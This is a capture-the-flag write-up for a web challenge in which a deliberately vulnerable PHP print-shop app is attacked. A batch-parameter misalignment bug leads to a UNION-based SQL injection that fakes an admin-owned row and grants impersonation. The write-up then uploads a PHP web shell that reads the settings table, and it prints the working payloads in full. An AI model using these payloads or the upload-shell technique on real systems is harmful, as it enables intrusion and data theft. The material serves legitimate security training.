# Nissernes Trykkeri Del 1: Mester-koden — writeup

| | |
| --- | --- |
| CTF | NC3CTF 2026 |
| CTFd id | 49 |
| Category | Web (tag hard) |
| Points | 664 (dynamic at solve) |
| Flag | `NC3{rasmus_koden_var_kun_hemmelig_for_browseren}` |

## Premise

Trykmester Rasmus's nephew wrote a whole case-management system in a week,
"maybe with AI", and put the entire source in `handout/`. The print shop's
mesterkode is stored in the database behind 6-7 layers of security. **Find it
without having access to anything.**

The handout is a small PHP 8.2 / MySQL app: eight routes over nine functions,
plus `Auth`, `Rutetavlen`, `TryksagRepository`, `Sagsbehandler` and `Database`.

## What blocks the obvious path

The flag lives in `indstillinger` (`trykkeriets_mesterkode`), and **no route
reads that table**. The only way out is the RCE sink: `skabelon_upload` writes
`indhold` verbatim to `app/skabeloner/<navn>.php`, which Apache serves and
executes. That route is gated on the `trykmester` role.

Three things normally close the gate:

- `Auth::harRolle` reads only `$_SERVER['HTTP_AUTHORIZATION']`, so a batch
  sub-request can never carry its own token.
- `rasmus` is the only trykmester, and his bcrypt digest is
  `YnVJbQ1234567890abcdefghijklmno` — typed by hand, so `password_verify` never
  succeeds.
- `POST /api/brugere` hardcodes `'laerling'`, and the only route that can write
  `trykmester` is itself gated on `trykmester`.

The gate's one escape hatch is `Auth::visSom()`, which sets a static that
`nuvaerendeBruger()` returns *first*. Its only caller is
`skabelon_forhandsvis`, and that needs a `tryksager` row with
`type='skabelon_forslag'`, `status='publiceret'` and `ejer_id=1`. The database
has none, and no route creates one.

## The bug that opens it

`Sagsbehandler::behandl` runs three passes over the batch, and the second does
not keep its indices aligned with the first:

```php
// pass 1 — appends for EVERY input
$fundneRuter[] = $parsed === null ? null : Rutetavlen::find(...);

// pass 2 — `continue` on a bad sti, so it appends NOTHING for that input
if ($parsed === null) { continue; }
$valideret[] = ['params' => Rutetavlen::saniter(...)];

// pass 3 — indexes by the pass-1 position
foreach ($fundneRuter as $i => $match) {
    $indgang = $valideret[$i] ?? null;
```

So `count($valideret) == n − (bad stis)` while `count($fundneRuter) == n`. Every
bad `sti` shifts all later parameters down by one, and pass 3 hands route *i*
the parameters of input *i + (bad stis before i)*.

That is the lever. A sub-request's parameters are sanitised under **its own**
route's schema, and `saniter` leaves **undeclared** fields raw. So a parameter
can be sanitised by one route and then delivered to a different handler.

`tryksager_liste` is the payoff:

```php
if (is_array($udelad)) {
    $liste = implode(',', array_map('intval', $udelad));
} else {
    $liste = (string)$udelad;      // RAW
}
$where .= " AND trykker_id NOT IN ($liste)";
```

`saniter`'s `int_liste` branch always returns an array, so the raw `else` branch
looks dead. But when `udelad_trykker` arrives from a sub-request whose schema
does **not** declare it — for example `tryksager/{id}`, which declares only
`id` — `saniter`'s default branch keeps it a raw string. The shift then hands
that string to the list handler, the `else` runs, and the value is interpolated
straight into the SQL.

## The chain, in one batch

```json
{"forespoergsler": [
  {"sti": "//x",                                  "metode": "GET"},
  {"sti": "/api/tryksager",                       "metode": "GET"},
  {"sti": "/api/tryksager/1?udelad_trykker=<inj>","metode": "GET"},
  {"sti": "/api/skabeloner/forhandsvis",          "metode": "GET"},
  {"sti": "/api/skabeloner/forhandsvis?forslag_id=9", "metode": "GET"},
  {"sti": "/api/skabeloner",                      "metode": "POST"},
  {"sti": "/api/skabeloner?navn=s2&indhold=<php>","metode": "POST"}
]}
```

The injection synthesises the missing row through the raw `NOT IN` clause:

```
1) UNION SELECT 9,'skabelon_forslag','publiceret',1,'forslag','x',1,1,1,'u',NOW() -- -
```

What each slot does:

| index | handler slot | parameters it actually receives | effect |
| --- | --- | --- | --- |
| 0 | — (bad `sti`) | — | 404, and shifts every later index by one |
| 1 | `tryksager_liste` | index 2's, whose schema leaves `udelad_trykker` raw | the UNION injects row 9; `cacheForhaand` caches it |
| 2 | `skabelon_forhandsvis` | index 3's | 200, `ikke_fundet` |
| 3 | `skabelon_forhandsvis` | index 4's `forslag_id=9` | reads cached row 9, `ejer_id=1` → **`Auth::visSom(rasmus)`** |
| 4 | `skabelon_upload` | index 5's | 200 |
| 5 | `skabelon_upload` | index 6's `navn`/`indhold` | gate now passes as rasmus → **writes `skabeloner/s2.php`** |

The response confirms both ends:

```
3  200  {"status":"forhaandsvisning","forslag_id":9,"indsender":"rasmus"}
5  200  {"status":"oploadet","sti":"/skabeloner/s2.php"}
```

## Reading the flag

The uploaded template executes as PHP. `getenv()` is empty in the container, so
the shell requires `config.php` for the database constants:

```php
<?php require "/var/www/html/config.php";
$d = new PDO("mysql:host=".DB_HOST.";dbname=".DB_NAME.";charset=utf8mb4", DB_USER, DB_PASSWORD);
foreach ($d->query("SELECT navn,vaerdi FROM indstillinger") as $r) {
    echo $r["navn"], " = ", $r["vaerdi"], "\n";
}
```

`GET /skabeloner/s2.php`:

```
trykkeriets_mesterkode = NC3{rasmus_koden_var_kun_hemmelig_for_browseren}
```

## Notes on the build

- **No SQL injection elsewhere.** Every value is quoted, cast, or type-hinted.
  The unescaped `$id` in `TryksagRepository::hent` is held by `int $id` plus
  `declare(strict_types=1)` plus `(int)` casts at both callers.
- **Two pieces of dead code hold the raw paths:** `TryksagRepository::opret`
  (column names from `array_keys`, no caller) and the `else` branch of the
  `NOT IN` list — which the parameter shift resurrects.
- **`TryksagRepository`'s cache is authoritative within a request** and can hold
  values the database never had: `cacheForhaand` stores list rows for any id,
  and `gem` caches the caller's array. That is what lets the injected row 9
  reach `skabelon_forhandsvis` in the same request.

## Artifacts

- `work/web_nissernes-trykkeri-del-1-mester-koden/` — the handout source.
- `notes.md` — the full working record, including the mermaid call-flow map and
  seventeen passes of probes.
